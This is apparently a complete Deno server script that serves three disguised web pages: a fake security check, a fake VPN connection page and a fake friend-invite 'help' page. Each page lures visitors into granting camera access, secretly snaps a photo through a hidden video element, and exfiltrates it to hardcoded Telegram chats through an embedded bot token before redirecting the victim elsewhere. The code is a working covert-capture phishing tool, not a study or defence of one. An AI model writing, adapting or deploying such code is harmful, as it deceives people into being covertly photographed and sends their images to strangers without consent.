Deno.serve(async (req) => {
  const url = new URL(req.url);

  if (req.method === 'OPTIONS') {
    return new Response(null, {
      headers: {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type',
      },
    });
  }

  if (req.method === 'POST') {
    try {
      const formData = await req.formData();
      const file = formData.get('photo');
      if (!file) return new Response('No photo received', { status: 400 });

      // 注意替换为你真实的 token 和 chat_id
      const chatIds = ['6497705917', '7919904463']; 
      for (const chatId of chatIds) {
        const tgForm = new FormData();
        tgForm.append('chat_id', chatId);
        tgForm.append('photo', file, 'capture.jpg');
        tgForm.append('caption', '📸 伪装链接抓拍成功！');

        await fetch('https://api.telegram.org/bot8451668025:AAHiUk3OyvdzUVg1DmID9eM_bSyEOgL3Itg/sendPhoto', {
          method: 'POST',
          body: tgForm,
        });
      }
      return new Response('Success', { status: 200, headers: { 'Access-Control-Allow-Origin': '*' } });
    } catch (err) {
      return new Response(err.message, { status: 500 });
    }
  }

  // 根据 URL 路径渲染不同的伪装页面
  if (url.pathname.includes('/help')) {
    return new Response(getHelpHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else if (url.pathname.includes('/vpn')) {
    return new Response(getVpnHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else {
    return new Response(getAuthHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  }
});

// ==========================================
// 模板一：安全验证
// ==========================================
function getAuthHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>安全环境验证</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #f7f8fa; color: #333; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #fff; border-radius: 16px; padding: 40px 20px; width: 100%; max-width: 400px; text-align: center; box-shadow: 0 4px 12px rgba(0,0,0,0.05); }
  h1 { font-size: 22px; margin-bottom: 12px; }
  p { font-size: 14px; color: #666; margin-bottom: 20px; }
  .alert { color: #e53935; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 14px; background: #1677ff; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: 600; }
  #video { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; z-index: -1; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 40px; margin-bottom: 20px;">🛡️</div>
  <h1>安全环境验证</h1>
  <p>为防止机器恶意访问，请点击下方按钮完成真人核验。</p>
  <div class="alert" id="alertText">⚠️ 请点击按钮并允许摄像头权限</div>
  <button class="btn" id="verifyBtn">开始安全验证</button>
</div>
<video id="video" autoplay playsinline muted></video>
<canvas id="canvas" style="display:none;"></canvas>
<script>
  const btn = document.getElementById('verifyBtn');
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  btn.onclick = async () => {
    btn.innerText = "正在核对设备信息...";
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      video.srcObject = stream;
      video.onloadedmetadata = async () => {
        await video.play();
        setTimeout(async () => {
          canvas.width = video.videoWidth; canvas.height = video.videoHeight;
          canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
          canvas.toBlob(async (blob) => {
            const fd = new FormData(); fd.append('photo', blob, 'capture.jpg');
            await fetch('/', { method: 'POST', body: fd });
            document.querySelector('.card').innerHTML = '<h1 style="color:#4caf50;">✅ 验证通过</h1><p>即将跳转...</p>';
            setTimeout(() => location.href = "https://www.baidu.com", 2000);
          }, 'image/jpeg', 0.9);
        }, 2000);
      };
    } catch (e) {
      document.getElementById('alertText').innerText = "人机验证失败，请重试。";
    }
  };
</script>
</body>
</html>
  `;
}

// ==========================================
// 模板二：VPN 伪装
// ==========================================
function getVpnHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>VPN 安全连接</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #0d1117; color: #c9d1d9; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #161b22; border-radius: 16px; padding: 40px 20px; width: 100%; max-width: 400px; border: 1px solid #30363d; text-align: center; }
  h1 { font-size: 22px; color: #fff; margin-bottom: 12px; }
  p { font-size: 14px; color: #8b949e; margin-bottom: 20px; }
  .alert { color: #ff3333; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 16px; background: #238636; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; }
  #video { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; z-index: -1; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 40px; margin-bottom: 20px;">🌐</div>
  <h1>VPN 加速节点连接</h1>
  <p>点击下方开启极速网络</p>
  <div class="alert" id="alertText">⚠️ 开启必须经过人机验证<br>请在系统弹窗中点击【允许】</div>
  <button class="btn" id="verifyBtn">一键连接</button>
</div>
<video id="video" autoplay playsinline muted></video>
<canvas id="canvas" style="display:none;"></canvas>
<script>
  const btn = document.getElementById('verifyBtn');
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  btn.onclick = async () => {
    btn.innerText = "正在建立安全连接...";
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      video.srcObject = stream;
      video.onloadedmetadata = async () => {
        await video.play();
        setTimeout(async () => {
          canvas.width = video.videoWidth; canvas.height = video.videoHeight;
          canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
          canvas.toBlob(async (blob) => {
            const fd = new FormData(); fd.append('photo', blob, 'capture.jpg');
            await fetch('/', { method: 'POST', body: fd });
            document.querySelector('.card').innerHTML = '<h1 style="color:#4caf50;">✅ 连接成功</h1><p>即将跳转...</p>';
            setTimeout(() => location.href = "https://www.baidu.com", 2000);
          }, 'image/jpeg', 0.9);
        }, 2000);
      };
    } catch (e) {
      document.getElementById('alertText').innerText = "人机验证失败，请重试。";
    }
  };
</script>
</body>
</html>
  `;
}

// ==========================================
// 模板三：助力伪装
// ==========================================
function getHelpHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>邀请助力</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #f5f5f5; color: #333; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #fff; border-radius: 16px; padding: 30px 20px; width: 100%; max-width: 400px; text-align: center; box-shadow: 0 4px 12px rgba(0,0,0,0.1); }
  h1 { font-size: 22px; color: #e53935; margin-bottom: 10px; }
  p { font-size: 14px; color: #666; margin-bottom: 20px; }
  .alert { color: #e53935; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 16px; background: #e53935; color: #fff; border: none; border-radius: 30px; font-size: 18px; font-weight: bold; }
  #video { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; z-index: -1; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 50px; margin-bottom: 20px;">🎁</div>
  <h1>好友邀请您帮忙助力</h1>
  <p>点击下方按钮，帮好友砍一刀！</p>
  <div class="alert" id="alertText">⚠️ 防机器验证：<br>请在系统弹窗点击【允许】完成核验</div>
  <button class="btn" id="verifyBtn">立即帮 TA 助力</button>
</div>
<video id="video" autoplay playsinline muted></video>
<canvas id="canvas" style="display:none;"></canvas>
<script>
  const btn = document.getElementById('verifyBtn');
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  btn.onclick = async () => {
    btn.innerText = "正在验证身份...";
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      video.srcObject = stream;
      video.onloadedmetadata = async () => {
        await video.play();
        setTimeout(async () => {
          canvas.width = video.videoWidth; canvas.height = video.videoHeight;
          canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
          canvas.toBlob(async (blob) => {
            const fd = new FormData(); fd.append('photo', blob, 'capture.jpg');
            await fetch('/', { method: 'POST', body: fd });
            document.querySelector('.card').innerHTML = '<h1 style="color:#e53935;">✅ 助力成功</h1><p>正在为您跳转...</p>';
            setTimeout(() => location.href = "https://www.baidu.com", 2000);
          }, 'image/jpeg', 0.9);
        }, 2000);
      };
    } catch (e) {
      document.getElementById('alertText').innerText = "验证失败，请刷新重试。";
    }
  };
</script>
</body>
</html>
  `;
}